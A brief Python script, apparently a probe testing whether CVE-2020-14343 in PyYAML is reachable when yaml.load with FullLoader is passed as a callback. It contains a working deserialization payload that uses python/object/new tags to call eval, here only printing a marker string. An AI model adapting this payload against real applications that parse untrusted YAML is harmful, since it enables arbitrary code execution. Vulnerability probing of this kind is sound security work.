import yaml

print("Starting held-out callback + PyYAML test...")
print("PyYAML version:", yaml.__version__)

payload = """
!!python/object/new:tuple
- !!python/object/new:map
  - !!python/name:eval
  - ["print('CVE_2020_14343_PROBE_EXECUTED')"]
"""

def dispatch(loader, data):
    print("CALLBACK: invoking loader argument")
    return loader(data, Loader=yaml.FullLoader)

print("Passing yaml.load as callback...")
result = dispatch(yaml.load, payload)

print("\nRUNTIME_REACHED: callback -> yaml.load")
print("yaml.load returned:", result)
